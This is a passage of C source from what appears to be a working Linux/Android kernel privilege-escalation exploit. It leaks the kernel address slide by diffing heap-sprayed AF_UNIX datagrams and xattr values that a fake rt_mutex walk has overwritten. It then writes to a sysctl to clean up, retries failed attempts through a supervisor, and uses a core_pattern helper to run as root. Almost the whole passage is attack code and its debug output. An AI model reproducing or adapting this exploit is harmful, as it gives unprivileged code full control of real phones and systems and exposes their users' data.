/* Read the sprayed datagrams back and look for a task pointer the kernel wrote
 * into our fake lock's ->owner during the walk.
 *
 * try_to_take_rt_mutex() does rt_mutex_set_owner(lock, task) while the chain is
 * walking, so the fake lock's owner field ends up holding a real task_struct
 * pointer.  With AF_UNIX datagrams that page is still owned by the socket, so
 * recv(MSG_PEEK) hands it back -- exactly the "capture owner" step the HLK
 * reference uses, and the only way to learn a real task pointer without any
 * kernel symbol.
 */
/* Diff every peeked datagram against the payload we sent: the socket that
 * holds the page the kernel touched is the one with differences, and the
 * differing offsets are exactly the fields the walk wrote. */
static void capture_diff(const unsigned char *sent, size_t len)
{
	static unsigned char buf[SPRAY_BYTES + 64];
	int best = -1, best_n = 0;

	int dbg_shown = 0;
	for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
		int fd = spray_sockets[1][i][1];
		errno = 0;
		ssize_t n = recv(fd, buf, SPRAY_BYTES, MSG_PEEK | MSG_DONTWAIT);
		if (dbg_shown < 3) {
			printf("[capture] peek sock %u fd=%d n=%zd errno=%d\n",
			       i, fd, n, errno);
			fflush(stdout);
			dbg_shown++;
		}
		if (n < (ssize_t)len)
			continue;
		int nd = 0;
		for (size_t k = 0; k + 7 < len; k += 8)
			if (memcmp(buf + k, sent + k, 8))
				nd++;
		if (len >= 0x1558 && memcmp(buf + 0x1550, sent + 0x1550, 8))
			printf("[capture] sock %u FT.sched_class=%#llx sent=%#llx\n",
			       i, (unsigned long long)*(uint64_t *)(buf + 0x1550),
			       (unsigned long long)*(uint64_t *)(sent + 0x1550));
		if (nd > best_n) {
			best_n = nd;
			best = (int)i;
		}
	}
	printf("[capture] best socket=%d changed=%d\n", best, best_n);
	if (best < 0 || !best_n)
		return;
	int fd = spray_sockets[1][best][1];
	ssize_t n = recv(fd, buf, SPRAY_BYTES, MSG_PEEK | MSG_DONTWAIT);
	if (n < (ssize_t)len)
		return;
	for (size_t k = 0; k + 7 < len; k += 8) {
		uint64_t a, b;
		if (!memcmp(buf + k, sent + k, 8))
			continue;
		memcpy(&a, sent + k, 8);
		memcpy(&b, buf + k, 8);
		printf("[capture]   +%#04zx: %#llx -> %#llx\n", k,
		       (unsigned long long)a, (unsigned long long)b);
	}
	fflush(stdout);
}


/* AF_UNIX readback, done right: MSG_PEEK only ever exposes the *head* of a
 * socket's receive queue, and the spray puts SPRAY_PER_SOCKET (=8) datagrams
 * per socket, so peeking once per socket inspects 1/8 of the 4096 datagrams --
 * that is why scap-r11 concluded "peek cannot see kernel writes".  Drain every
 * socket instead and diff every datagram we sent: recv() copies the skb data
 * area back to us, and that area *is* the order-3 kmalloc buffer the walk wrote
 * into.  This is the device-shaped readback (the phone's SELinux domain denies
 * xattr, but plain AF_UNIX send/recv is allowed). */
static void capture_unix_drain(const unsigned char *sent, size_t len)
{
	static unsigned char buf[SPRAY_BYTES + 64];
	int hit = -1, hit_changed = 0;
	unsigned long scanned = 0, dropped = 0;
	uint64_t leaked = 0;
	uint64_t sent_sc = 0;

	/* Fail closed: any early return below must leave no stale slide behind. */
	g_cap_slide = 0;

	/* MSG_PEEK only exposes the head of a receive queue, and the spray leaves
	 * SPRAY_PER_SOCKET (=8) datagrams per socket, so glancing once per socket
	 * inspects 1/8 of the 4096 datagrams -- that sampling artefact is what
	 * scap-r11 read as "the kernel's writes are not visible to MSG_PEEK".
	 *
	 * Walk each queue one datagram at a time: PEEK the head and diff it against
	 * what we sent; if it is untouched, recv() it away so the next datagram
	 * becomes the head.  If it *is* ours, stop and leave it queued: consuming
	 * it would free the skb and with it the order-3 buffer that our fake lock
	 * lives in, and the credential chain still needs that page for five more
	 * pointer writes.  Never recv()/close() these sockets afterwards for the
	 * same reason. */
	printf("[capture] scan start len=%zu socks=%d\n", len, SPRAY_SOCKS);
	fflush(stdout);
	int dbg = 0;
	for (unsigned i = 0; i < SPRAY_SOCKS && hit < 0; i++) {
		int fd = spray_sockets[1][i][1];
		for (;;) {
			errno = 0;
			ssize_t n = recv(fd, buf, SPRAY_BYTES, MSG_PEEK | MSG_DONTWAIT);
			if (dbg < 8) {
				printf("[capture]   peek i=%u fd=%d n=%zd errno=%d\n",
				       i, fd, n, errno);
				dbg++;
				fflush(stdout);
			}
			if (n <= 0)
				break;
			scanned++;
			if (n < (ssize_t)len)
				break;
			int nd = 0;
			for (size_t k = 0; k + 7 < len; k += 8)
				if (memcmp(buf + k, sent + k, 8))
					nd++;
			if (!nd) {
				errno = 0;
				ssize_t r = recv(fd, buf, SPRAY_BYTES, MSG_DONTWAIT);
				if (r > 0) {
					dropped++;
				} else if (dropped == 0 && scanned <= 3) {
					printf("[capture]   consume i=%u failed r=%zd errno=%d\n",
					       i, r, errno);
					fflush(stdout);
				}
				continue;
			}
			hit = (int)i;
			hit_changed = nd;
			break;   /* our page: leave the datagram (and its page) queued */
		}
	}
	printf("[capture] unix scan: peeks=%lu dropped=%lu hit socket=%d changed=%d%s\n",
	       scanned, dropped, hit, hit_changed,
	       hit >= 0 ? " (datagram left queued, page stays alive)" : "");
	if (hit < 0) {
		printf("[capture] unix scan: no touched datagram found\n");
		fflush(stdout);
		return;
	}
	{
		size_t cand_off[2] = { CAP_SCLASS_PAYLOAD_OFF, 0 };
		int n_cand = 1;
#ifdef GL_SPRAY_HAS_FRAG_COPY
		cand_off[1] = SPRAY_FRAG_OFF + CAP_SCLASS_PAYLOAD_OFF;
		n_cand = 2;
#endif
		int valid = 0, chosen = -1;
		uint64_t chosen_val = 0, chosen_sent = 0;
		for (int c = 0; c < n_cand; c++) {
			uint64_t v = 0, s = 0;
			memcpy(&v, buf + cand_off[c], 8);
			memcpy(&s, sent + cand_off[c], 8);
			uint64_t sl = v - GL_LINK_RT_SCHED_CLASS;
			if (v >= 0xffff000000000000ull && v != s &&
			    (sl & 0x1fffffull) == 0) {
				valid++;
				if (chosen < 0) {
					chosen = c;
					chosen_val = v;
					chosen_sent = s;
				}
			}
		}
		if (valid == 1) {
			leaked = chosen_val;
			sent_sc = chosen_sent;
			g_cap_slide = leaked - GL_LINK_RT_SCHED_CLASS;
		}
		for (size_t k = 0; k + 7 < len; k += 8) {
			uint64_t a, b;
			if (!memcmp(buf + k, sent + k, 8))
				continue;
			memcpy(&a, sent + k, 8);
			memcpy(&b, buf + k, 8);
			size_t koff = k;
#ifdef GL_SPRAY_HAS_FRAG_COPY
			if (k >= SPRAY_FRAG_OFF)
				koff = k - SPRAY_FRAG_OFF;
#endif
			printf("[capture]   +%#04zx (kernel %#zx): %#llx -> %#llx\n",
			       k, koff + GL_HDR,
			       (unsigned long long)a, (unsigned long long)b);
		}
		printf("[capture] FT.sched_class candidates=%d valid=%d "
		       "chosen=%s\n", n_cand, valid,
		       chosen == 0 ? "head" : chosen == 1 ? "frag" : "none");
		if (valid == 1) {
			printf("[capture] FT.sched_class @payload+%#x "
			       "(hit_copy=%s) = %#llx (sent %#llx)\n",
			       (unsigned)cand_off[chosen],
			       chosen == 1 ? "frag" : "head",
			       (unsigned long long)leaked,
			       (unsigned long long)sent_sc);
		} else {
			printf("[capture] FT.sched_class AMBIGUOUS/INVALID "
			       "(valid=%d); fail-closed\n", valid);
		}
		if (g_cap_slide && (g_cap_slide & 0x1fffffull) == 0)
			printf("[capture] DRAIN-CAPTURE-OK slide=%#llx "
			       "2MB_aligned=1 hit_copy=%s\n",
			       (unsigned long long)g_cap_slide,
			       chosen == 1 ? "frag" : "head");
		else
			printf("[capture] DRAIN-CAPTURE-FAIL (leaked=%#llx "
			       "sent=%#llx canonical=%d changed=%d slide=%#llx "
			       "aligned=%d valid=%d)\n",
			       (unsigned long long)leaked,
			       (unsigned long long)sent_sc,
			       leaked >= 0xffff000000000000ull,
			       leaked != sent_sc,
			       (unsigned long long)g_cap_slide,
			       (g_cap_slide & 0x1fffffull) == 0, valid);
	}
#ifndef GL_NO_KALLSYMS
	{
		uint64_t text_slide = g_cap_text_rt ?
			g_cap_text_rt - 0xffffff8008080000ull : 0;
		printf("[capture] kallsyms rt_sched_class=%#llx _text=%#llx  %s\n",
		       (unsigned long long)g_cap_rt_sched,
		       (unsigned long long)g_cap_text_rt,
		       g_cap_rt_sched && g_cap_rt_sched == leaked
			   ? "MATCH (slide capture OK)" : "MISMATCH");
		printf("[capture] SLIDE leaked=%#llx text=%#llx agree=%d\n",
		       (unsigned long long)g_cap_slide,
		       (unsigned long long)text_slide,
		       g_cap_slide == text_slide);
	}
#endif
	fflush(stdout);
}
#endif /* !GL_R6_CAPTURE_PREP */
#endif

#ifdef GL_CAPTURE_XATTR
/* The xattr path: getxattr() is the *only* medium on which the kernel's writes
 * into the reclaimed page have been observed to come back (gl-probeq-r18/r19).
 * Payload offset k is kernel address S + GL_HDR + k, so the value the walk
 * writes into FT->sched_class (FT = S+0x1400, field +0x150) is at payload
 * offset 0x1550 - GL_HDR = 0x1530 for the xattr geometry.
 *
 * Every value is read back and diffed word by word; the best (most changed)
 * one is dumped offset by offset, and the sched_class slot is checked against
 * kallsyms' own rt_sched_class when that is readable (QEMU rehearsal only). */
static void capture_xattr_diff(const unsigned char *sent, size_t len)
{
	static unsigned char rb[XATTR_PAYLOAD];
	int best = -1, best_n = 0, best_sc = -1;
	uint64_t leaked = 0;
	uint64_t sent_sc = 0;

	g_cap_slide = 0;
	memcpy(&sent_sc, sent + CAP_SCLASS_PAYLOAD_OFF, 8);

	for (int i = 0; i < XATTR_MAX_CALLS; i++) {
		char nm[32];
		snprintf(nm, sizeof nm, "security.k%d", i);
		ssize_t rn = getxattr(g_xattr_path[i], nm, rb, sizeof rb);
		if (rn < (ssize_t)len)
			continue;
		int nd = 0;
		for (size_t k = 0; k + 7 < len; k += 8)
			if (memcmp(rb + k, sent + k, 8))
				nd++;
		if (nd > best_n) {
			best_n = nd;
			best = i;
		}
		/* the decisive page: the slot the walk writes &rt_sched_class into */
		if (memcmp(rb + CAP_SCLASS_PAYLOAD_OFF,
			   sent + CAP_SCLASS_PAYLOAD_OFF, 8)) {
			uint64_t v;
			memcpy(&v, rb + CAP_SCLASS_PAYLOAD_OFF, 8);
			if (v >= 0xffff000000000000ull && v != sent_sc)
				best_sc = i;
		}
	}
	if (best_sc >= 0)
		best = best_sc;
	if (best < 0 || !best_n) {
		printf("[capture] xattr: no changed page among %d values\n",
		       XATTR_MAX_CALLS);
		fflush(stdout);
		return;
	}
	{
		char nm[32];
		snprintf(nm, sizeof nm, "security.k%d", best);
		if (getxattr(g_xattr_path[best], nm, rb, sizeof rb) < (ssize_t)len)
			return;
	}
	printf("[capture] xattr best index=%d changed=%d\n", best, best_n);
	for (size_t k = 0; k + 7 < len; k += 8) {
		uint64_t a, b;
		if (!memcmp(rb + k, sent + k, 8))
			continue;
		memcpy(&a, sent + k, 8);
		memcpy(&b, rb + k, 8);
		printf("[capture]   +%#04zx (kernel %#zx): %#llx -> %#llx\n",
		       k, k + GL_HDR, (unsigned long long)a,
		       (unsigned long long)b);
	}
	memcpy(&leaked, rb + CAP_SCLASS_PAYLOAD_OFF, 8);
	if (leaked >= 0xffff000000000000ull && leaked != sent_sc) {
		uint64_t sl = leaked - GL_LINK_RT_SCHED_CLASS;
		if ((sl & 0x1fffffull) == 0)
			g_cap_slide = sl;
	}
	printf("[capture] FT.sched_class @payload+%#x = %#llx (sent %#llx)\n",
	       CAP_SCLASS_PAYLOAD_OFF, (unsigned long long)leaked,
	       (unsigned long long)sent_sc);
	printf("[capture] SLIDE=%#llx (leaked - %#llx) 2MB_aligned=%d\n",
	       (unsigned long long)g_cap_slide,
	       (unsigned long long)GL_LINK_RT_SCHED_CLASS,
	       g_cap_slide && (g_cap_slide & 0x1fffffull) == 0);
#ifndef GL_NO_KALLSYMS
	{
		/* QEMU rehearsal cross-check, three independent ways in one boot:
		 *  - the captured value must equal this boot's rt_sched_class;
		 *  - captured - link-time rt_sched_class must be the same 2 MB
		 *    aligned slide as text_rt - link-time _text;
		 *  - /syms.txt (0644, written by the harness from /proc/kallsyms)
		 *    carries random_table, so it gives the same slide again without
		 *    needing root.
		 * Link-time constants are from build/System.map of the QEMU kernel. */
		uint64_t syms_random = 0, leaked_slide = 0, text_slide = 0;
		FILE *sf = fopen("/syms.txt", "r");
		if (sf) {
			char sym[160], ty;
			unsigned long long ad;
			while (fscanf(sf, "%llx %c %159s", &ad, &ty, sym) == 3)
				if (!strcmp(sym, "random_table")) {
					syms_random = ad;
					break;
				}
			fclose(sf);
		}
		if (leaked)
			leaked_slide = leaked - 0xffffff80095cdca0ull;
		if (g_cap_text_rt)
			text_slide = g_cap_text_rt - 0xffffff8008080000ull;
		printf("[capture] kallsyms rt_sched_class=%#llx _text=%#llx  %s\n",
		       (unsigned long long)g_cap_rt_sched,
		       (unsigned long long)g_cap_text_rt,
		       g_cap_rt_sched && g_cap_rt_sched == leaked
			   ? "MATCH (slide capture OK)" : "MISMATCH");
		printf("[capture] SLIDE leaked=%#llx text=%#llx syms(random_table %#llx)=%#llx "
		       "aligned=%d agree=%d\n",
		       (unsigned long long)leaked_slide,
		       (unsigned long long)text_slide,
		       (unsigned long long)syms_random,
		       (unsigned long long)(syms_random - 0xffffff800a66e670ull),
		       (leaked_slide & 0x1fffffull) == 0,
		       leaked_slide == text_slide &&
			   (!syms_random ||
			    leaked_slide == syms_random - 0xffffff800a66e670ull));
	}
#endif
	fflush(stdout);
}
#endif

/* C3/C4 (review): every failure path after write1 leaves random_table[5].data
 * pointing at kernel heap that can be freed under us, and every exit after
 * arming the pipes closes them (anon_pipe_buf_release() would put_page() a slab
 * page).  So all of those paths come here: repoint the sysctl at a >= 0x18-byte
 * object we own and never free (the S1 payload page -- the rb_erase collateral
 * write at value+0x10 then stays inside our own page), then park for ever.
 * g_cap_slide must be non-zero: without it the random_table address itself is
 * wrong and the restore write would target unrelated memory. */
static void gl_park_safe(int hwfd, const char *why)
{
	#ifdef GL_R6_CAPTURE_PREP
	uint64_t scrub = g_gl_page.base ? g_gl_page.base + 0x700 : 0;
	#else
	uint64_t scrub = g_gl_page.base ? g_gl_page.base + 0x2000 : 0;
	#endif
	int rb = -1;

	if (g_gl_random_table && g_cap_slide &&
	    !(g_cap_slide & 0x1fffffull) && scrub) {
		uint64_t cl = (!g_pair_reuse && !gl_pair_reused())
				      ? s1_pair(GL_PAIR_CLEANUP)
				      : 0;
		if (cl)
			rb = gl_write(cl, g_gl_page.task,
				      g_gl_random_table + GL_BOOTID_SLOT, scrub,
				      hwfd, 1);
	}
	printf("[gl] CLEANUP(%s): boot_id data -> %#llx rc=%d; parking for ever "
	       "(no second attempt in this boot)\n", why,
	       (unsigned long long)scrub, rb);
	fflush(stdout);
	for (;;)
		pause();
}

#ifdef GL_R9_SUPERVISOR
/* ---- R9: same-boot safe relaunch supervisor -------------------------------
 * An attempt that fails BEFORE any glstage entry (no W/O threads, no
 * CMP_REQUEUE_PI) exits with GL_R9_RETRY_EXIT (42).  The supervisor (a bare
 * fork/waitpid/kill/poll loop, low priority) then SIGKILLs the whole attempt
 * process group, reaps it, and forks a fresh attempt (same boot, fresh clean
 * state).  Any failure after glstage entry is made non-retryable at runtime
 * by gl_glstage_entered()/gl_cmp_started(): r9_retry_code() parks instead of
 * returning 42.  See work/diag/DEVICE-FIX-PLAN-R9.md (rev5). */
#define GL_R9_RETRY_EXIT 42
#define GL_R9_SETPGID_FAIL_EXIT 43
#define R9_ATTEMPT_CONTINUE (-12345)
static int g_r9_enabled;
static int g_r9_no_supervisor;
static int g_r9_sup_pid;	/* supervisor pid as seen by the attempt */

static int r9_retry_code(int r8code)
{
	if (!g_r9_enabled)
		return r8code;
	if (gl_glstage_entered() || gl_cmp_started()) {
		/* The process entered glstage (or issued CMP_REQUEUE_PI): W/O
		 * threads and a stale waiter may exist, so exit_group/killpg is
		 * unsafe.  Never return 42 here: park fail-closed. */
		printf("[r9] WALK-STARTED-ABORT code=%d -> park\n", r8code);
		fflush(stdout);
		for (;;)
			pause();
	}
	if (r8code == 1 || r8code == 3 || r8code == 5 || r8code == 6)
		return GL_R9_RETRY_EXIT;
	return r8code;
}

static void r9_retry_exit(int r8code)
{
	exit(r9_retry_code(r8code));
}

static long r9_env_clamp(const char *name, long dflt, long lo, long hi)
{
	const char *v = getenv(name);
	if (!v || !*v)
		return dflt;
	char *end = NULL;
	errno = 0;
	long x = strtol(v, &end, 10);
	if (errno != 0 || end == v || *end != '\0')
		return dflt;
	if (x < lo)
		x = lo;
	if (x > hi)
		x = hi;
	return x;
}

static uint64_t r9_mono_ms(void)
{
	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000ull + (uint64_t)ts.tv_nsec / 1000000ull;
}

/* Reads the same zoneinfo numbers the R6 monitor uses; returns 1 if the
 * board gate should give up (free < floor), 0 otherwise. */
static int r9_board_gate_would_give_up(void)
{
	struct r6_zone_snap z;
	if (r6_zone_read(&z) != 0)
		return 1;	/* fail-closed: cannot read -> give up */
	long A = r6_zone_A(&z), fl = r6_zone_a_floor(&z);
	printf("[r9] board-gate free=%ld floor=%ld hh=%ld\n", A, fl, z.hh);
	fflush(stdout);
	return (A < fl) ? 1 : 0;
}

/* Returns R9_ATTEMPT_CONTINUE in the forked attempt child (which then falls
 * through into the R8 main body); never returns that value in the parent. */
static int r9_supervisor_main(int argc, char **argv)
{
	(void)argc;
	(void)argv;
	int sup = (int)getpid();
	/* Capture the caller's nice before raising our own: every attempt
	 * inherits the supervisor's nice across fork (Linux sched_fork copies
	 * static_prio), and the R8-validated chain must run at the same nice
	 * as a directly launched gl (normally 0).  The attempt restores this
	 * in its branch below. */
	errno = 0;
	int saved_nice = getpriority(PRIO_PROCESS, 0);
	if (saved_nice == -1 && errno != 0) {
		printf("[r9] WARN: getpriority failed errno=%d\n", errno);
		saved_nice = 0;
	}
	if (saved_nice < -20)
		saved_nice = -20;
	if (saved_nice > 19)
		saved_nice = 19;
	/* Become a child subreaper so orphaned attempt descendants (sleepers,
	 * KernelSnitch children) are reparented to us rather than to init and
	 * can be reaped in the ESRCH poll below (zombies keep a process group
	 * visible to kill(-pgid, 0)).  Best effort. */
	if (prctl(PR_SET_CHILD_SUBREAPER, 1, 0, 0, 0) != 0)
		printf("[r9] WARN: PR_SET_CHILD_SUBREAPER failed errno=%d\n",
		       errno);
	/* Best effort: keep the supervisor out of the way of the nice -20 W on
	 * its singleton CPU.  RLIMIT_NICE>=1 is guaranteed by the device precheck
	 * (uid2000 has 40); ignore failure. */
	if (setpriority(PRIO_PROCESS, 0, 19) != 0)
		printf("[r9] WARN: setpriority(+19) failed errno=%d\n", errno);
	int max = (int)r9_env_clamp("GL_R9_MAX_ATTEMPTS", 3, 1, 10);
	long backoff = r9_env_clamp("GL_R9_BACKOFF_MS", 1000, 0, 60000);
	printf("[r9] supervisor pid=%d pgid=%d max_attempts=%d backoff_ms=%ld "
	       "saved_nice=%d\n", sup, (int)getpgrp(), max, backoff,
	       saved_nice);
	fflush(stdout);

	for (int n = 1; n <= max; n++) {
		pid_t pid = fork();
		if (pid == 0) {
			int skip_setpgid = 0;
#ifdef GL_R9_TEST_SETPGIDFAIL
			/* QEMU-only fault injection: attempt 1 skips setpgid on
			 * both sides so the parent must take the
			 * getpgid(pid)!=pid / setpgid-unverified branch. */
			if (n == 1)
				skip_setpgid = 1;
#endif
			if (!skip_setpgid && setpgid(0, 0) != 0)
				_exit(GL_R9_SETPGID_FAIL_EXIT);
			if (prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0) != 0)
				_exit(GL_R9_SETPGID_FAIL_EXIT);
			if (getppid() != sup)
				_exit(GL_R9_SETPGID_FAIL_EXIT);
			g_r9_sup_pid = sup;
			if (setpriority(PRIO_PROCESS, 0, saved_nice) != 0)
				printf("[r9] WARN: restore nice=%d failed "
				       "errno=%d\n", saved_nice, errno);
			printf("[r9] attempt %d/%d child nice=%d\n", n, max,
			       saved_nice);
			fflush(stdout);
			char ab[16];
			snprintf(ab, sizeof ab, "%d", n);
			setenv("GL_R9_ATTEMPT", ab, 1);
			g_r9_enabled = 1;
			return R9_ATTEMPT_CONTINUE;
		}
		if (pid < 0) {
			printf("[r9] fork-failed errno=%d\n", errno);
			fflush(stdout);
			return 1;
		}
#ifndef GL_R9_TEST_SETPGIDFAIL
		(void)setpgid(pid, pid);
#else
		if (n != 1)
			(void)setpgid(pid, pid);
#endif
		if (getpgid(pid) != pid) {
			int ge = errno;
			printf("[r9] setpgid-unverified pid=%d errno=%d\n",
			       (int)pid, ge);
			fflush(stdout);
			kill(pid, SIGKILL);
			waitpid(pid, NULL, 0);
			printf("[r9] attempt %d/%d exit=%d -> stop\n", n, max,
			       GL_R9_SETPGID_FAIL_EXIT);
			fflush(stdout);
			return GL_R9_SETPGID_FAIL_EXIT;
		}
		printf("[r9] attempt %d/%d pid=%d pgid_ok=1\n", n, max,
		       (int)pid);
		fflush(stdout);
		int st = 0;
		uint64_t last_hb = r9_mono_ms();
		for (;;) {
			pid_t r = waitpid(pid, &st, WNOHANG);
			if (r == pid)
				break;
			if (r < 0 && errno != EINTR) {
				printf("[r9] waitpid-failed errno=%d\n", errno);
				fflush(stdout);
				return 1;
			}
			uint64_t now = r9_mono_ms();
			if (now - last_hb >= 60000) {
				printf("[r9] heartbeat attempt=%d pid=%d\n", n,
				       (int)pid);
				fflush(stdout);
				last_hb = now;
			}
			usleep(1000000);
		}
		int code = WIFEXITED(st)
				   ? WEXITSTATUS(st)
				   : (WIFSIGNALED(st) ? 128 + WTERMSIG(st) : 1);
		if (code != GL_R9_RETRY_EXIT) {
			printf("[r9] attempt %d/%d exit=%d -> stop\n", n, max,
			       code);
			fflush(stdout);
			/* Best effort: make sure no attempt descendants remain.
			 * The attempt's pgid was verified above (getpgid(pid)
			 * == pid), so -pid is the attempt's own group and never
			 * the supervisor's.  The supervisor exits right after,
			 * so no ESRCH poll is needed; subreaper-orphans are
			 * reparented to init when we exit. */
			kill(-pid, SIGKILL);
			return code;
		}
		printf("[r9] attempt %d/%d exit=42 -> retry\n", n, max);
		fflush(stdout);
		kill(-pid, SIGKILL);
		uint64_t t0 = r9_mono_ms();
		int gone = 0, reaped = 0;
		while (r9_mono_ms() - t0 < 10000) {
			/* Reap orphaned descendants reparented to us (subreaper)
			 * so zombies do not keep the group visible. */
			for (;;) {
				pid_t w = waitpid(-1, NULL, WNOHANG);
				if (w <= 0)
					break;
				reaped++;
			}
			if (kill(-pid, 0) != 0 && errno == ESRCH) {
				gone = 1;
				break;
			}
			usleep(50000);
		}
		/* One last reap pass so no zombie of ours outlives the group. */
		for (;;) {
			pid_t w = waitpid(-1, NULL, WNOHANG);
			if (w <= 0)
				break;
			reaped++;
		}
#if defined(GL_R9_TEST_ABORT)
		printf("[r9] killpg-clean pid=%d reaped=%d gone=%d\n",
		       (int)pid, reaped, gone);
		fflush(stdout);
#endif
		if (!gone)
			printf("[r9] killpg-timeout pid=%d\n", (int)pid);
		fflush(stdout);
		if (backoff)
			usleep((useconds_t)backoff * 1000u);
		if (n < max) {
			const char *bg = getenv("GL_R9_BOARD_GATE");
			if (bg && strcmp(bg, "1") == 0 &&
			    r9_board_gate_would_give_up()) {
				printf("[r9] board-gate: giving up after "
				       "attempt %d\n", n);
				fflush(stdout);
				return GL_R9_RETRY_EXIT;
			}
		}
	}
	printf("[r9] attempts exhausted\n");
	fflush(stdout);
	return GL_R9_RETRY_EXIT;
}
#endif

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    {
        /* Keep the driver (and the W/O threads it spawns) alive across an
         * adb shell disconnect / Ctrl-C while the chain is in flight.  The
         * targeted child B is hardened separately just before write1.  A
         * pending ignored signal never interrupts a thread inside a syscall.
         */
        sigset_t blocked;
        sigemptyset(&blocked);
        sigaddset(&blocked, SIGHUP);
        sigaddset(&blocked, SIGINT);
        sigaddset(&blocked, SIGTERM);
        sigaddset(&blocked, SIGPIPE);
        if (sigprocmask(SIG_BLOCK, &blocked, NULL) != 0)
            printf("[gl] WARN: sigprocmask(SIG_BLOCK) failed errno=%d\n",
                   errno);
    }
    g_argv1 = argc > 1 ? argv[1] : (char *)"0xffffffc000000000";
    g_argv2 = argc > 2 ? argv[2] : (char *)"0xffffffc080000000";
    if (getenv("GL_S2_MODE") ||
        (argc > 3 && strncmp(argv[3], "--s2", 4) == 0) /* trailing newline: the init does not NUL-terminate the last glarg */)
        g_s2_mode = 1;
    /* --carrier-only: device pre-flight that stops before any kernel write.
     * Both the argv form and GL_CARRIER_ONLY=1 are accepted (the device harness
     * hands glargs over the kernel command line, which cannot carry env). */
    if (getenv("GL_CARRIER_ONLY") ||
        (argc > 3 && strncmp(argv[3], "--carrier-only", 14) == 0))
        g_carrier_only_mode = 1;
    /* core_pattern is "|/tmp/h h", so the kernel starts us with argv[1]=="h".
     * At that point we are uid 0. */
    if (argc > 1 && strcmp(argv[1], "h") == 0)
        return gl_helper_main("/tmp/rooted");
    int gdb_mode = argc >= 4 && strcmp(argv[3], "gdb") == 0;
    g_offline_diag = argc >= 4 && strcmp(argv[3], "offline") == 0;
    if (argc < 3) {
        fprintf(stderr, "usage: %s KERNEL_VA_START KERNEL_VA_END [gdb|offline]\n",
                argv[0]);
        return 2;
    }
#ifdef GL_R9_SUPERVISOR
    /* R9: dispatched strictly after the helper (`h`), --s2, --carrier-only,
     * gdb/offline mode checks and the argc<3 check.  The supervisor forks an
     * attempt child which returns R9_ATTEMPT_CONTINUE and falls through into
     * the unchanged R8 body below; the supervisor parent never returns. */
    if (argc >= 4 && strcmp(argv[3], "--no-supervisor") == 0)
        g_r9_no_supervisor = 1;
    {
        const char *sup = getenv("GL_SUP");
        if (sup && strcmp(sup, "0") == 0)
            g_r9_no_supervisor = 1;
    }
    if (!g_r9_no_supervisor && !g_s2_mode && !g_carrier_only_mode &&
        !gdb_mode && !g_offline_diag) {
        int r9rc = r9_supervisor_main(argc, argv);
        if (r9rc != R9_ATTEMPT_CONTINUE)
            return r9rc;
    }
#if defined(GL_R9_TEST_RETRY) || defined(GL_R9_TEST_NONRETRY)
    {
        const char *att = getenv("GL_R9_ATTEMPT");
        int an = att ? atoi(att) : 0;
        if (an == 1) {
#if defined(GL_R9_TEST_RETRY)
            printf("[r9] R9-TEST-RETRY attempt=1\n");
            fflush(stdout);
            exit(GL_R9_RETRY_EXIT);
#elif defined(GL_R9_TEST_NONRETRY)
            printf("[r9] R9-TEST-NONRETRY attempt=1\n");
            fflush(stdout);
            exit(1);
#endif
        }
    }
#endif
#endif
    /* R8: cache the original allowed cpuset mask before any runtime pin,
     * fork, or carrier-only path.  gl_write selects waiter/park CPUs from
     * this cached mask (the later CPU2 capture pin must not shrink it). */
    {
        cpu_set_t orig;
        CPU_ZERO(&orig);
        if (sched_getaffinity(0, sizeof(orig), &orig) != 0) {
            printf("[gl] WARN: sched_getaffinity(0) failed errno=%d; "
                   "gl_write will fail closed\n", errno);
        } else {
            gl_set_host_cpus(&orig);
            printf("[gl] host-cpus: count=%d main_cpu=%d\n",
                   CPU_COUNT(&orig), sched_getcpu());
        }
        fflush(stdout);
    }
    /* R8: RLIMIT_NICE must allow nice -20 (kernel encoding 40).  Device
     * uid2000 already has 40 (work/tmp/r7-precheck-final.out); QEMU is root
     * here, before setresuid(2000), and raises it. */
    {
        struct rlimit nl;
        if (getrlimit(RLIMIT_NICE, &nl) != 0) {
            printf("[gl] WARN: getrlimit(RLIMIT_NICE) failed errno=%d\n",
                   errno);
        } else {
            if (nl.rlim_cur != RLIM_INFINITY && nl.rlim_cur < 40) {
                rlim_t want_max = nl.rlim_max;
                if (want_max != RLIM_INFINITY && want_max < 40)
                    want_max = 40;
                struct rlimit nw;
                nw.rlim_cur = 40;
                nw.rlim_max = want_max;
                if (setrlimit(RLIMIT_NICE, &nw) != 0)
                    printf("[gl] WARN: setrlimit(RLIMIT_NICE,40) failed "
                           "errno=%d\n", errno);
                else
                    nl = nw;
            }
            printf("[gl] RLIMIT_NICE cur=%llu max=%llu\n",
                   (unsigned long long)(nl.rlim_cur == RLIM_INFINITY
                                            ? ~0ull
                                            : nl.rlim_cur),
                   (unsigned long long)(nl.rlim_max == RLIM_INFINITY
                                            ? ~0ull
                                            : nl.rlim_max));
        }
        fflush(stdout);
    }
#if defined(GL_TEST_RT_PREEMPT) && !defined(GL_DEVICE_BUILD)
    {
        struct rlimit rl;
        rl.rlim_cur = 1;
        rl.rlim_max = 1;
        if (setrlimit(RLIMIT_RTPRIO, &rl) != 0) {
            printf("[gl] WARN: setrlimit(RLIMIT_RTPRIO,1) failed errno=%d\n",
                   errno);
        } else {
            struct rlimit got;
            if (getrlimit(RLIMIT_RTPRIO, &got) == 0)
                printf("[gl] RTPRIO cur=%llu max=%llu\n",
                       (unsigned long long)got.rlim_cur,
                       (unsigned long long)got.rlim_max);
        }
        fflush(stdout);
    }
#endif
#ifdef GL_SHIZUKU_STARTER
    /* Route A: resolve pm path / starter / log before any fork or groom. */
    shizuku_resolve_paths();
#endif
#ifdef GL_NO_KALLSYMS
    /* Assertion for the zero-symbol build: nothing in this binary can open
     * /proc/kallsyms or /syms.txt.  gl_ksym() compiles to "return -1" (see
     * glstage.c) and the /syms.txt cross-check in capture_xattr_diff() is
     * compiled out, so the strings are not even present in the image:
     *   strings build/ghostlock-scapq-nosym | grep -c 'kallsyms\|syms.txt' == 0
     * Every kernel address used below is link-time (build/kout-arm64/System.map)
     * plus the slide the fake-task capture produces. */
    printf("[gl] syms: disabled (GL_NO_KALLSYMS: no /proc/kallsyms, no /syms.txt, "
           "no GL_SYMS_FILE; addresses = System.map + captured slide)\n");
    fflush(stdout);
#endif

    /* Do NOT pin this process, and in particular do not pin the KernelSnitch
     * child that inherits our affinity mask.
     *
     * Pinning to one CPU looked harmless (it presumably stabilises timing), but
